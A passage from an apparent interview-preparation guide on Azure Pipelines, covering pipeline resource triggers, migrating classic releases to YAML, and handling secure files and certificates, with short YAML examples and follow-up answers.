**Use `resources.pipelines` with a `trigger` so a pipeline runs when another completes, and consumes its artifacts. Use `resources.repositories` for multi-repo checkout.**

```yaml
resources:
  pipelines:
    - pipeline: build
      source: orders-ci
      trigger:
        branches: { include: [main] }
steps:
  - download: build
    artifact: drop
```

> **Follow-up trap:** "How do you know which build version you're deploying?" `$(resources.pipeline.build.runName)` / `runID` — log and tag the deployment with it for traceability.

### Q43. Classic release pipelines vs YAML?
**Level:** Basic

**Classic releases are UI-configured with visual stages and approvals. YAML is pipeline as code with environments and checks. Microsoft's direction is YAML. Classic still works but new features land in YAML.**

> **Follow-up trap:** "How do you migrate?" Export each classic task to YAML ("View YAML" on tasks), recreate stages as YAML stages with deployment jobs, move approvals to environment checks, and move variables to variable groups.

### Q44. How do you handle secure files and certificates in Azure Pipelines?
**Level:** Intermediate

**Upload them to Library → Secure files (encrypted, permission-controlled) and use `DownloadSecureFile@1`, which places them in a temp path deleted after the job. Better: keep certificates in Key Vault and fetch them at runtime.**

```yaml
- task: DownloadSecureFile@1
  name: kubeconfig
  inputs: { secureFile: aks-prod.kubeconfig }
- script: kubectl --kubeconfig $(kubeconfig.secureFilePath) get nodes
```

> **Follow-up trap:** "Is a long-lived kubeconfig a good idea?" No. Prefer a Kubernetes service connection using Azure RBAC/WIF, or `az aks get-credentials` with the pipeline identity and kubelogin.

---
